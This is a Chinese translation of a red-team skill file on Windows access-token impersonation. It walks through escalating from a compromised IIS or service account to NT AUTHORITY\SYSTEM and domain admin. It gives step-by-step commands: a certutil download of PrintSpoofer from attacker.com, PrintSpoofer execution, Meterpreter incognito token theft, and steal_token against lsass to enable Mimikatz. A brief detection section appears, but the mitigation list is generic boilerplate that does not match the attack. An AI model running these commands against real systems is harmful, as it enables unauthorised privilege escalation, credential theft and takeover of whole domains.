---
name: windows-token-impersonation
title: Windows Token 模拟
description: 利用访问令牌模拟（Access Token Impersonation）在 Windows 操作系统上执行高级权限提升。当你攻陷了以 Local Service 或 Network Service 运行的服务时使用本技能（通常借助 Potato 系列漏洞利用或 Metasploit/Incognito），以提升到最高权限级别：NT AUTHORITY\SYSTEM。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [privilege-escalation, token-impersonation, incognito, potato-exploits, seimpersonateprivilege, red-teaming]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/privilege-escalation/windows-token-impersonation/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Windows Token 模拟

## 使用场景
- 当攻陷 IIS Web 服务器或 SQL 服务器并实现代码执行，从而获得低权限服务账户（例如 `IIS APPPOOL\DefaultAppPool`）时。
- 当执行 `whoami /priv` 命令后发现存在 `SeImpersonatePrivilege` 或 `SeAssignPrimaryTokenPrivilege` 时。
- 用于从本地管理员跃升到 `NT AUTHORITY\SYSTEM`，绕过禁止直接访问注册表/LSASS 的用户账户控制（UAC）限制。


## 前置条件
- 目标环境的授权范围与交战规则
- 在攻击/分析平台上安装了适当的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：认证令牌侦察

```text
# 概念：Windows 使用访问令牌（类似数字身份证）来授予用户、
# 进程和线程对资源的访问权限。当更高权限的账户（例如 System）
# 与某个服务交互时，它会在内存中留下自己令牌的一份副本。

# 1. 建立初始 Shell。
# 2. 检查当前权限：
whoami /priv

# 关键输出评估：
# Privilege Name                Description                               State   
# =========================     ====================================    ========
# SeImpersonatePrivilege        Impersonate a client after auth          Enabled 
# SeAssignPrimaryTokenPrivilege Replace a process level token            Enabled 

# 如果你看到 `SeImpersonatePrivilege`，该系统在功能上已被攻陷。你可以提升到 SYSTEM。
```

### 阶段 2：“Potato”家族漏洞利用（JuicyPotato、PrintSpoofer、GodPotato）

```bash
# 概念：如果你持有 `SeImpersonatePrivilege`，你只需要一个 SYSTEM 级别的进程
# 来与你的进程通信。"Potato"漏洞利用会强制 NT AUTHORITY\SYSTEM 账户
# 尝试对你控制的本地管道进行 NTLM 认证。
# 一旦 SYSTEM 接触到你的管道，你就复制它的访问令牌，并用它启动一个新的 Shell。

# 场景：IIS Web Shell 执行。

# 1. 将 PrintSpoofer（Windows Server 2016-2022 的现代等价工具）传输到目标。
certutil -urlcache -f http://attacker.com/PrintSpoofer64.exe C:\Windows\Temp\PrintSpoofer64.exe

# 2. 执行（强制打印后台处理服务通过命名管道进行认证）
C:\Windows\Temp\PrintSpoofer64.exe -i -c cmd.exe

# 3. 验证：
# [v] Found privilege: SeImpersonatePrivilege
# [v] Named pipe listening...
# [v] CreateProcessAsUser() OK
# Microsoft Windows [Version 10.0.19041]
whoami
# 结果：nt authority\system
```

### 阶段 3：使用 Metasploit 窃取令牌（Incognito）

```text
# 概念：标准管理员若不走 UAC 与调试权限的繁琐流程，无法直接从内存（LSASS）读取密码。
# 然而，管理员常常会让高权限令牌滞留在并发进程之中
# （例如通过 RDP 在后台登录的域管理员）。

# 1. 在已攻陷主机上的 Metasploit Meterpreter 会话中：
meterpreter > load incognito

# 2. 枚举当前在内存中流转的可用令牌：
meterpreter > list_tokens -u

# 输出评估：
# Delegation Tokens Available
# ========================================
# NT AUTHORITY\SYSTEM
# CORP\DomainAdmin
# CORP\BackupServiceManager

# 3. 执行模拟：
meterpreter > impersonate_token "CORP\DomainAdmin"

# 4. 结果：
# 你现在正以域管理员身份进行模拟。之后每一次网络穿越交互（例如 WMI）
# 都会出示域管理员令牌，让你无需知道实际密码即可完全访问域控制器。
```

### 阶段 4：操纵令牌权限（EnableAllTokenPrivs）

```text
# 概念：你在技术上可能已是 `NT AUTHORITY\SYSTEM`，却发现自己被禁止
# 访问 LSASS，因为你当前线程的令牌出于安全考虑已原生剥离了 `SeDebugPrivilege`。

# 动作：你必须动态调整令牌权限。
# 在 Metasploit 中：
meterpreter > getsystem 
meterpreter > steal_token <PID of lsass.exe expected running as full SYSTEM>

# 在 C# / PowerShell 后渗透 API 中：
# 使用 `AdjustTokenPrivileges` Windows API 以编程方式在当前活动线程上重新启用 `SeDebugPrivilege`，
# 从而获得安全执行 Mimikatz 的能力。
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Achieve Initial Shell] --> B[Execute `whoami /priv`]
    B --> C{SeImpersonatePrivilege Enabled?}
    C -->|Yes| D[Determine OS Version]
    D -->|Windows Server 2016+| E[Deploy PrintSpoofer, RoguePotato, or GodPotato]
    D -->|Windows < 10 / Server 2012| F[Deploy JuicyPotato or RottenPotato]
    E --> G[Gain NT AUTHORITY\\SYSTEM]
    F --> G
    C -->|No| H{Is user a Local Administrator?}
    H -->|Yes| I[Use Incognito mode / Token Impersonation to hijack Domain Admin tokens]
    H -->|No| J[Impersonation impossible. Search for Unquoted Service Paths / Kernel exploits]
```

## 🔵 蓝队检测与防御
- **禁用打印后台处理服务**：绝大多数令牌强制提升攻击（如 PrintSpoofer）都依赖强制那个古老的打印后台处理服务（`spoolsv.exe`）。Microsoft 强烈建议在所有域控制器与 Web 服务器上禁用该服务，除非物理上连接了打印硬件。
- **服务账户加固**：绝不要使用拥有提升令牌权限的账户来运行网站或后台服务，除非确有明确必要。使用现代虚拟账户或 IIS 应用程序池标识部署的应用会继承严格限制，使令牌操纵变得极为困难。
- **检测异常的进程血缘**：对监控 `CreateProcessWithTokenW` 或 `CreateProcessAsUserW` 函数在核心授权系统进程（如 `svchost.exe` 或 `lsass.exe`）之外执行的 SIEM 规则积极告警。发现 IIS 工作进程（`w3wp.exe`）利用模拟来启动 `cmd.exe`，是 Potato 类漏洞利用的严重级指标。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| 访问令牌（Access Token） | 一个对象，完整封装了登录进程在 Windows 内核上行事的安全上下文（身份与权限） |
| SeImpersonatePrivilege | 一项强大的权限，明确设计用于允许可信服务代表连接的用户行事（例如 IIS 服务器以用户身份写文件） |
| NT AUTHORITY\SYSTEM | Windows 机器上至高无上的本地账户。拥有比本地管理员还要高得多的核心权限，实质上拥有操作系统的全部所有权 |
| 强制（Coercion） | 操纵操作系统，利用某个易受攻击的 API（如 MS-RPRN）向恶意监听器执行一次经授权的 NTLM 认证握手 |

## 输出格式
```
红队权限提升场景
======================================
战术：权限提升（访问令牌操纵 T1134）
目标：WebServer-04（Windows Server 2019）
漏洞：应用程序池服务权限

描述：
初始立足点通过一个不受限文件上传漏洞建立，导致 WebServer-04 上出现一个活跃的 ASPX Web Shell。该 Shell 在 `IIS APPPOOL\WebStore` 服务账户的上下文中执行。

通过 `whoami /priv` 对该 Web Shell 环境进行枚举，表明该服务身份启用了 `SeImpersonatePrivilege`。

为利用这一架构性配置错误，红队部署了 `PrintSpoofer64.exe` 工具 Payload。利用该可执行文件，原生 Windows 打印后台处理服务被强制通过一个由攻击者定义的命名管道进行认证。该进程拦截了通信校验产生的 `NT AUTHORITY\SYSTEM` 访问令牌，将其结构复制到内存中，并执行了第二个 C2 Beacon，运行于新获取的 SYSTEM 上下文中。

影响：
立即的纵向权限提升，导致主机被完全攻陷，允许转储 LSASS 内存、使安全软件失效，以及后续的持久化横向移动活动。
```

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化，并严格进行类型检查。
- **最小权限：** 限制组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Ired.team：[Token Impersonation Incognito](https://www.ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- ITM4n（PrintSpoofer 作者）：[PrintSpoofer - Abusing Impersonation Privileges](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- MITRE ATT&CK：[Access Token Manipulation (T1134)](https://attack.mitre.org/techniques/T1134/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/privilege-escalation/windows-token-impersonation/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
